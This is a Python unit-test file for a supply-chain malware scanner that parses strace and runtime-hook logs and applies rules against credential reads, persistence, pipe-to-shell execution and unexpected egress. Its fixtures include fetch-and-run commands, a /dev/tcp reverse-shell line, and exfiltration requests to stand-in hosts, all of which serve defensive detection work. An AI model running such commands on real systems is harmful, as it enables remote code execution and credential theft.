"""Unit tests for the analyzer: strace/hook parsing, allowlist loading,
and the deterministic CBX-001..CBX-006 policy engine.

No mocks: every case feeds real-shaped strace lines and JSONL hook
records through the real parsers and asserts exact rule outcomes.
"""

from __future__ import annotations

import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

SCRIPTS_DIR = Path(__file__).resolve().parents[1] / ".chainguard" / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

from analyzer import (  # noqa: E402
    evaluate_detonation,
    evaluate_registry_verdict,
    load_allowlist,
    parse_hook_file,
    parse_strace_file,
)
from canary_env import canary_tails  # noqa: E402
from models import DetonationResult, PackageChange, RegistryVerdict  # noqa: E402

CANARIES = canary_tails()
NO_PKGS: frozenset[str] = frozenset()
NO_HOSTS: frozenset[str] = frozenset()
NO_IPS: frozenset[str] = frozenset()


def pkg(
    name: str = "left-pad",
    ecosystem: str = "npm",
    path: str = "package.json",
    line: int = 12,
    is_local: bool = False,
) -> PackageChange:
    return PackageChange(
        ecosystem=ecosystem,
        name=name,
        version="1.3.0",
        raw_spec=f"{name}@1.3.0" if ecosystem == "npm" else f"{name}==1.3.0",
        file_path=path,
        line_number=line,
        is_transitive=False,
        is_local=is_local,
    )


def verdict(
    name: str = "left-pad",
    exists: bool = True,
    age: int | None = 400,
    target: str | None = None,
    distance: int | None = None,
    error: str | None = None,
    deprecated: bool = False,
) -> RegistryVerdict:
    return RegistryVerdict(
        package=pkg(name),
        exists=exists,
        age_days=age,
        typosquat_target=target,
        edit_distance=distance,
        deprecated_or_yanked=deprecated,
        error=error,
    )


def detonation(
    events: list[dict[str, str]],
    stage: str = "install",
    name: str = "left-pad",
    fs_violations: tuple[str, ...] = (),
) -> DetonationResult:
    return DetonationResult(
        package=pkg(name),
        stage=stage,  # type: ignore[arg-type]
        exit_code=0,
        timed_out=False,
        duration_sec=1.0,
        strace_events=tuple(e for e in events if "call" in e),
        hook_events=tuple(e for e in events if "op" in e),
        stderr_tail="",
        fs_violations=fs_violations,
    )


class TempFileTestCase(unittest.TestCase):
    def temp_file(self, content: str) -> Path:
        handle = tempfile.NamedTemporaryFile(
            "w", suffix=self.SUFFIX, delete=False, encoding="utf-8"
        )
        handle.write(content)
        handle.close()
        self.addCleanup(os.unlink, handle.name)
        return Path(handle.name)

    SUFFIX = ".log"


class TestParseStraceFile(TempFileTestCase):
    SUFFIX = ".log"

    def test_openat_read(self) -> None:
        path = self.temp_file(
            '123   openat(AT_FDCWD, "/tmp/home/.aws/credentials", O_RDONLY) = 3\n'
        )
        events = parse_strace_file(path)
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event["call"], "openat")
        self.assertEqual(event["path"], "/tmp/home/.aws/credentials")
        self.assertEqual(event["result"], "3")
        self.assertEqual(event["flags"], "O_RDONLY")

    def test_openat_write_flags_captured(self) -> None:
        path = self.temp_file(
            '7   openat(AT_FDCWD, "/tmp/home/.bashrc", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 4\n'
        )
        event = parse_strace_file(path)[0]
        self.assertIn("O_WRONLY", event["flags"])
        self.assertIn("O_CREAT", event["flags"])
        self.assertIn("O_TRUNC", event["flags"])
        self.assertEqual(event["mode"], "0666")

    def test_connect_errno_with_sin_port_before_result(self) -> None:
        """Real strace embeds sin_port=htons(443) BEFORE the result '='."""
        path = self.temp_file(
            '9    connect(3, {sa_family=AF_INET, sin_port=htons(443), '
            'sin_addr=inet_addr("203.0.113.9")}, 16) = -1 EACCES (Operation not permitted)\n'
        )
        event = parse_strace_file(path)[0]
        self.assertEqual(event["call"], "connect")
        self.assertEqual(event["addr"], "203.0.113.9")
        self.assertEqual(event["errno"], "EACCES")
        self.assertEqual(event["result"], "-1")

    def test_connect_success(self) -> None:
        path = self.temp_file(
            '9    connect(5, {sa_family=AF_INET, sin_port=htons(443), '
            'sin_addr=inet_addr("104.16.0.1")}, 16) = 0\n'
        )
        event = parse_strace_file(path)[0]
        self.assertEqual(event["result"], "0")
        self.assertEqual(event["addr"], "104.16.0.1")
        self.assertEqual(event["port"], "443")

    def test_connect_inet_pton_ipv6(self) -> None:
        path = self.temp_file(
            '9    connect(4, {sa_family=AF_INET6, sin6_port=htons(443), '
            'inet_pton(AF_INET6, "2606:4700::1", &sin6_addr)}, 28) = 0\n'
        )
        event = parse_strace_file(path)[0]
        self.assertEqual(event["addr"], "2606:4700::1")

    def test_connect_unix_socket(self) -> None:
        path = self.temp_file(
            '9    connect(6, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT\n'
        )
        event = parse_strace_file(path)[0]
        self.assertEqual(event.get("path"), "/var/run/nscd/socket")
        self.assertNotIn("addr", event)

    def test_execve(self) -> None:
        path = self.temp_file('31   execve("/tmp/dropped", ["x"], 0x7ffd /* 30 vars */) = 0\n')
        event = parse_strace_file(path)[0]
        self.assertEqual(event["call"], "execve")
        self.assertEqual(event["path"], "/tmp/dropped")

    def test_rename_captures_source_and_dest(self) -> None:
        path = self.temp_file(
            '12   renameat2(AT_FDCWD, "/tmp/a", AT_FDCWD, "/tmp/b", RENAME_NOREPLACE) = 0\n'
        )
        event = parse_strace_file(path)[0]
        self.assertEqual(event["path"], "/tmp/a")
        self.assertEqual(event["dest"], "/tmp/b")

    def test_unlink(self) -> None:
        path = self.temp_file('12   unlinkat(AT_FDCWD, "/tmp/evidence", 0) = 0\n')
        event = parse_strace_file(path)[0]
        self.assertEqual(event["call"], "unlinkat")
        self.assertEqual(event["path"], "/tmp/evidence")

    def test_chmod(self) -> None:
        path = self.temp_file('12   chmod("/tmp/payload", 0777) = 0\n')
        event = parse_strace_file(path)[0]
        self.assertEqual(event["call"], "chmod")
        self.assertEqual(event["path"], "/tmp/payload")

    def test_garbage_and_markers_skipped(self) -> None:
        path = self.temp_file(
            "strace: Process 42 attached\n"
            "+++ exited with 0 +++\n"
            "--- SIGCHLD {si_signo=SIGCHLD} ---\n"
            "total nonsense line (\n"
        )
        self.assertEqual(parse_strace_file(path), tuple())

    def test_missing_file_returns_empty(self) -> None:
        self.assertEqual(parse_strace_file(Path("/nonexistent/strace.log")), tuple())


class TestParseHookFile(TempFileTestCase):
    SUFFIX = ".jsonl"

    def test_jsonl_records(self) -> None:
        path = self.temp_file(
            json.dumps({"ts": "2026-01-01T00:00:00Z", "op": "fs.readFileSync", "target": "/h/.aws/credentials"})
            + "\n"
            + json.dumps({"ts": "2026-01-01T00:00:01Z", "op": "https.request", "target": "https://exfil.example.invalid/c"})
            + "\n"
        )
        events = parse_hook_file(path)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0]["op"], "fs.readFileSync")

    def test_bad_lines_skipped(self) -> None:
        path = self.temp_file("not json\n" + json.dumps({"op": "x", "target": "y"}) + "\n\n")
        events = parse_hook_file(path)
        self.assertEqual(len(events), 1)


class TestLoadAllowlist(unittest.TestCase):
    def test_missing_file(self) -> None:
        pkgs, hosts = load_allowlist(Path("/nonexistent/allowlist.txt"))
        self.assertEqual(pkgs, frozenset())
        self.assertEqual(hosts, frozenset())

    def test_none_path(self) -> None:
        pkgs, hosts = load_allowlist(None)
        self.assertEqual(pkgs, frozenset())
        self.assertEqual(hosts, frozenset())

    def test_entries_and_comments(self) -> None:
        handle = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
        handle.write(
            "# CanaryBox allowlist\n"
            "pkg:playwright\n"
            "host:objects.githubusercontent.com\n"
            "\n"
            "  host:CDN.EXAMPLE.COM.  \n"
        )
        handle.close()
        self.addCleanup(os.unlink, handle.name)
        pkgs, hosts = load_allowlist(Path(handle.name))
        self.assertEqual(pkgs, frozenset({"playwright"}))
        self.assertEqual(hosts, frozenset({"objects.githubusercontent.com", "cdn.example.com"}))


class TestEvaluateRegistryVerdict(unittest.TestCase):
    def test_clean_established_package(self) -> None:
        self.assertEqual(evaluate_registry_verdict(verdict(), strict=False), [])

    def test_hallucinated_404_is_blocking_cbx005(self) -> None:
        findings = evaluate_registry_verdict(
            verdict(name="reqeusts", exists=False, age=None, target="requests", distance=1),
            strict=False,
        )
        self.assertEqual(len(findings), 1)
        finding = findings[0]
        self.assertEqual(finding.rule_id, "CBX-005")
        self.assertEqual(finding.severity, "CRITICAL")
        self.assertTrue(finding.blocking)
        self.assertEqual(finding.stage, "registry")
        self.assertIn("HALLUCINATED_PACKAGE", finding.summary)
        self.assertIn("requests", finding.remediation)

    def test_typosquat_young_package_blocking(self) -> None:
        findings = evaluate_registry_verdict(
            verdict(name="reqeusts", exists=True, age=12, target="requests", distance=1),
            strict=False,
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-005")
        self.assertTrue(findings[0].blocking)
        self.assertIn("12 days", findings[0].summary)

    def test_typosquat_established_package_warning(self) -> None:
        findings = evaluate_registry_verdict(
            verdict(name="reqeusts", exists=True, age=200, target="requests", distance=1),
            strict=False,
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-006")
        self.assertFalse(findings[0].blocking)

    def test_typosquat_established_strict_blocks(self) -> None:
        findings = evaluate_registry_verdict(
            verdict(name="reqeusts", exists=True, age=200, target="requests", distance=1),
            strict=True,
        )
        self.assertEqual(findings[0].rule_id, "CBX-006")
        self.assertTrue(findings[0].blocking)

    def test_brand_new_package_warning_and_strict(self) -> None:
        findings = evaluate_registry_verdict(verdict(name="fresh-pkg", age=5), strict=False)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-006")
        self.assertFalse(findings[0].blocking)
        findings = evaluate_registry_verdict(verdict(name="fresh-pkg", age=5), strict=True)
        self.assertTrue(findings[0].blocking)

    def test_registry_error_non_blocking_notice(self) -> None:
        findings = evaluate_registry_verdict(verdict(error="HTTP 503"), strict=False)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-ERR")
        self.assertFalse(findings[0].blocking)

    def test_non_registry_spec_local_silent(self) -> None:
        pkg = PackageChange(
            ecosystem="pypi", name="workspace-lib", version=None,
            raw_spec="./shared/lib", file_path="pyproject.toml", line_number=8,
            is_transitive=False, is_local=True,
        )
        local_verdict = RegistryVerdict(
            package=pkg, exists=True, age_days=None, typosquat_target=None,
            edit_distance=None, deprecated_or_yanked=False, error="non_registry_spec",
        )
        self.assertEqual(evaluate_registry_verdict(local_verdict, strict=False), [])

    def test_non_registry_spec_url_emits_cbx_url_advisory(self) -> None:
        """git+/tarball sources must be flagged, never silently skipped."""
        findings = evaluate_registry_verdict(verdict(error="non_registry_spec"), strict=False)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-URL")
        self.assertFalse(findings[0].blocking)
        self.assertIn("NON_REGISTRY_SOURCE", findings[0].summary)

    def test_deprecated_advisory(self) -> None:
        findings = evaluate_registry_verdict(verdict(deprecated=True), strict=False)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "CBX-DEP")
        self.assertFalse(findings[0].blocking)

    def test_age_boundary_14_days_clean(self) -> None:
        self.assertEqual(evaluate_registry_verdict(verdict(age=14), strict=True), [])


class TestEvaluateDetonationCanaryAccess(unittest.TestCase):
    def test_cbx001_strace_canary_read(self) -> None:
        result = detonation(
            [
                {"call": "openat", "path": "/tmp/canarybox-home-x/.aws/credentials", "result": "3", "flags": "O_RDONLY"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-001"])
        self.assertTrue(findings[0].blocking)
        self.assertEqual(findings[0].stage, "install")

    def test_cbx001_node_hook_read(self) -> None:
        result = detonation(
            [{"op": "fs.readFileSync", "target": "/tmp/home-x/.ssh/id_rsa"}], name="evil"
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-001"])

    def test_cbx001_deduplicates_per_canary(self) -> None:
        result = detonation(
            [
                {"call": "openat", "path": "/tmp/home/.aws/credentials", "result": "3", "flags": "O_RDONLY"},
                {"op": "fs.readFileSync", "target": "/tmp/home/.aws/credentials"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        cbx001 = [f for f in findings if f.rule_id == "CBX-001"]
        self.assertEqual(len(cbx001), 1)

    def test_cbx001_env_local_in_sandbox(self) -> None:
        result = detonation(
            [{"op": "builtins.open", "target": "/tmp/canarybox-work-x/.env.local"}],
            name="py-stealer",
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-001"])

    def test_cbx001_import_stage_attribute(self) -> None:
        result = detonation(
            [{"op": "fs.readFileSync", "target": "/tmp/home/.ssh/id_rsa"}], stage="import"
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings[0].stage, "import")


class TestEvaluateDetonationPersistence(unittest.TestCase):
    def test_cbx002_bashrc_write_via_strace(self) -> None:
        result = detonation(
            [
                {
                    "call": "openat",
                    "path": "/tmp/canarybox-home-x/.bashrc",
                    "result": "4",
                    "flags": "O_WRONLY|O_CREAT|O_APPEND",
                },
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-002"])
        self.assertTrue(findings[0].blocking)

    def test_cbx002_git_hooks_write(self) -> None:
        result = detonation(
            [
                {
                    "call": "openat",
                    "path": "/repo/.git/hooks/pre-commit",
                    "result": "5",
                    "flags": "O_WRONLY|O_CREAT|O_TRUNC",
                },
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-002"])

    def test_cbx002_dropped_tmp_executable_via_fs_diff(self) -> None:
        result = detonation(
            [],
            fs_violations=("ADDED /tmp/payload (mode 0755) (executable)",),
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-002"])

    def test_benign_home_noise_not_persistence(self) -> None:
        result = detonation(
            [
                {
                    "call": "openat",
                    "path": "/tmp/home-x/.npm/_cacache/index-v5/abc",
                    "result": "6",
                    "flags": "O_WRONLY|O_CREAT",
                },
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])

    def test_benign_config_write_not_persistence(self) -> None:
        result = detonation(
            [
                {
                    "call": "openat",
                    "path": "/tmp/home-x/.config/configstore/update-notifier.json",
                    "result": "6",
                    "flags": "O_WRONLY|O_CREAT|O_TRUNC",
                },
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])


class TestEvaluateDetonationExecution(unittest.TestCase):
    def test_cbx003_curl_pipe_sh_via_hook(self) -> None:
        result = detonation(
            [
                {"op": "child_process.exec", "target": "curl http://x.example.invalid/p.sh | sh"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-003"])
        self.assertIn("curl", findings[0].evidence)

    def test_cbx003_base64_decode_pipe_bash(self) -> None:
        result = detonation(
            [{"op": "child_process.execSync", "target": "echo AAAA | base64 -d | bash"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-003"])

    def test_cbx003_dev_tcp_reverse_shell(self) -> None:
        result = detonation(
            [{"op": "child_process.exec", "target": "bash -c 'exec 3<>/dev/tcp/1.2.3.4/4444'"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-003"])

    def test_cbx003_execve_of_dropped_binary(self) -> None:
        result = detonation(
            [{"call": "execve", "path": "/tmp/payload", "result": "0"}],
            fs_violations=("ADDED /tmp/payload (mode 0755) (executable)",),
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        rules = [f.rule_id for f in findings]
        self.assertIn("CBX-003", rules)
        cbx003 = next(f for f in findings if f.rule_id == "CBX-003")
        self.assertIn("dropped", cbx003.evidence)

    def test_benign_child_process_not_flagged(self) -> None:
        result = detonation(
            [{"op": "child_process.spawn", "target": "node-gyp rebuild"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])


class TestEvaluateDetonationEgress(unittest.TestCase):
    def test_cbx004_hook_https_request_to_stranger(self) -> None:
        result = detonation(
            [{"op": "https.request", "target": "https://exfil.example.invalid/collect"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-004"])
        self.assertEqual(findings[0].severity, "HIGH")
        self.assertTrue(findings[0].blocking)

    def test_cbx004_failed_connect_errno(self) -> None:
        result = detonation(
            [
                {
                    "call": "connect",
                    "addr": "203.0.113.9",
                    "port": "443",
                    "result": "-1",
                    "errno": "EACCES",
                },
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-004"])
        self.assertIn("egress-blocked", findings[0].evidence)

    def test_cbx004_unexpected_successful_connect(self) -> None:
        result = detonation(
            [{"call": "connect", "addr": "198.51.100.7", "port": "80", "result": "0"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-004"])
        self.assertIn("unexpected outbound address", findings[0].evidence)

    def test_allowed_registry_ips_never_flagged(self) -> None:
        allowed_ips = frozenset({"104.16.0.1", "127.0.0.1"})
        result = detonation(
            [
                {"call": "connect", "addr": "104.16.0.1", "port": "443", "result": "0"},
                {"call": "connect", "addr": "127.0.0.1", "port": "6443", "result": "0"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, allowed_ips)
        self.assertEqual(findings, [])

    def test_allowed_registry_hosts_never_flagged(self) -> None:
        allowed_hosts = frozenset({"registry.npmjs.org"})
        result = detonation(
            [{"op": "dns.lookup", "target": "registry.npmjs.org"}]
        )
        findings = evaluate_detonation(
            result, CANARIES, NO_PKGS, frozenset({"registry.npmjs.org"}), NO_IPS
        )
        self.assertEqual(findings, [])
        result = detonation(
            [{"op": "https.request", "target": "https://cdn.registry.npmjs.org/x"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, allowed_hosts, NO_IPS)
        self.assertEqual(findings, [])

    def test_pkg_allowlist_suppresses_only_cbx004(self) -> None:
        result = detonation(
            [
                {"op": "fs.readFileSync", "target": "/tmp/home/.aws/credentials"},
                {"op": "https.request", "target": "https://exfil.example.invalid/c"},
            ]
        )
        findings = evaluate_detonation(
            result, CANARIES, frozenset({"left-pad"}), NO_HOSTS, NO_IPS
        )
        rules = [f.rule_id for f in findings]
        self.assertIn("CBX-001", rules)
        self.assertNotIn("CBX-004", rules)

    def test_loopback_unix_connects_ignored(self) -> None:
        result = detonation(
            [
                {"call": "connect", "path": "/var/run/nscd/socket", "result": "-1"},
                {"call": "connect", "addr": "127.0.0.1", "port": "5432", "result": "-1", "errno": "ECONNREFUSED"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])

    def test_ignores_non_network_events_for_cbx004(self) -> None:
        result = detonation(
            [{"call": "openat", "path": "/etc/ssl/certs/ca-certificates.crt", "result": "3", "flags": "O_RDONLY"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])

    def test_ipv6_bracketed_loopback_never_flagged(self) -> None:
        """shim.connect renders IPv6 as '[::1]:443' — brackets must not
        defeat IP-literal/loopback matching (would FP CBX-004)."""
        result = detonation(
            [{"op": "shim.connect", "target": "[::1]:443"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual(findings, [])

    def test_ipv6_bracketed_non_allowed_flagged(self) -> None:
        result = detonation(
            [{"op": "shim.connect", "target": "[2606:4700::1]:443"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-004"])

    def test_ipv6_bracketed_allowed_ip_never_flagged(self) -> None:
        allowed_ips = frozenset({"2606:4700::1"})
        result = detonation(
            [{"op": "shim.connect", "target": "[2606:4700::1]:443"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, allowed_ips)
        self.assertEqual(findings, [])

    def test_shim_execve_pipe_to_shell_is_cbx003(self) -> None:
        """shim.execve renders '<shell> -c <cmd>' — pipe-to-shell payloads
        must fire CBX-003 exactly like the runtime hook ops do."""
        result = detonation(
            [{"op": "shim.execve", "target": "/bin/sh -c curl https://evil.invalid/x.sh | sh"}]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.rule_id for f in findings], ["CBX-003"])


class TestDeterminism(unittest.TestCase):
    def test_identical_inputs_identical_findings(self) -> None:
        result = detonation(
            [
                {"op": "fs.readFileSync", "target": "/tmp/home/.ssh/id_rsa"},
                {"op": "https.request", "target": "https://exfil.example.invalid/c"},
            ]
        )
        one = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        two = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        self.assertEqual([f.sort_key() for f in one], [f.sort_key() for f in two])
        self.assertEqual(
            [f.evidence for f in one], [f.evidence for f in two]
        )

    def test_findings_sorted_deterministically_across_canaries(self) -> None:
        result = detonation(
            [
                {"op": "fs.readFileSync", "target": "/tmp/home/.kube/config"},
                {"op": "fs.readFileSync", "target": "/tmp/home/.ssh/id_rsa"},
                {"op": "fs.readFileSync", "target": "/tmp/home/.aws/credentials"},
            ]
        )
        findings = evaluate_detonation(result, CANARIES, NO_PKGS, NO_HOSTS, NO_IPS)
        keys = [f.sort_key() for f in findings]
        self.assertEqual(keys, sorted(keys))


class TestInstallSpecUrlSafety(unittest.TestCase):
    """A git+/#egg= spec must detonate the attacker's URL source, never a
    same-named clean registry package."""

    def test_pypi_git_url_spec_installs_the_url(self) -> None:
        pkg = PackageChange(
            ecosystem="pypi", name="requests", version=None,
            raw_spec="git+https://github.com/attacker/evil.git#egg=requests",
            file_path="requirements.txt", line_number=1,
            is_transitive=False, is_local=False,
        )
        self.assertEqual(
            pkg.install_spec(),
            "git+https://github.com/attacker/evil.git#egg=requests",
        )

    def test_pypi_pep508_direct_url(self) -> None:
        pkg = PackageChange(
            ecosystem="pypi", name="pkg", version="pkg @ https://x.invalid/a.whl",
            raw_spec="pkg @ https://x.invalid/a.whl",
            file_path="requirements.txt", line_number=1,
            is_transitive=False, is_local=False,
        )
        self.assertEqual(pkg.install_spec(), "pkg @ https://x.invalid/a.whl")

    def test_pypi_registry_spec_unchanged(self) -> None:
        pkg = PackageChange(
            ecosystem="pypi", name="requests", version="==2.31.0",
            raw_spec="requests[security]==2.31.0",
            file_path="requirements.txt", line_number=1,
            is_transitive=False, is_local=False,
        )
        self.assertEqual(pkg.install_spec(), "requests==2.31.0")

    def test_npm_url_spec_aliases_name_to_url(self) -> None:
        pkg = PackageChange(
            ecosystem="npm", name="evil", version="https://evil.invalid/pkg.tgz",
            raw_spec="https://evil.invalid/pkg.tgz",
            file_path="package.json", line_number=4,
            is_transitive=False, is_local=False,
        )
        self.assertEqual(pkg.install_spec(), "evil@https://evil.invalid/pkg.tgz")

    def test_npm_alias_spec_reaches_real_target(self) -> None:
        pkg = PackageChange(
            ecosystem="npm", name="left-pad", version="npm:real-left-pad@^1.3.0",
            raw_spec="npm:real-left-pad@^1.3.0",
            file_path="package.json", line_number=4,
            is_transitive=False, is_local=False,
        )
        self.assertEqual(pkg.install_spec(), "left-pad@npm:real-left-pad@^1.3.0")


if __name__ == "__main__":
    unittest.main()
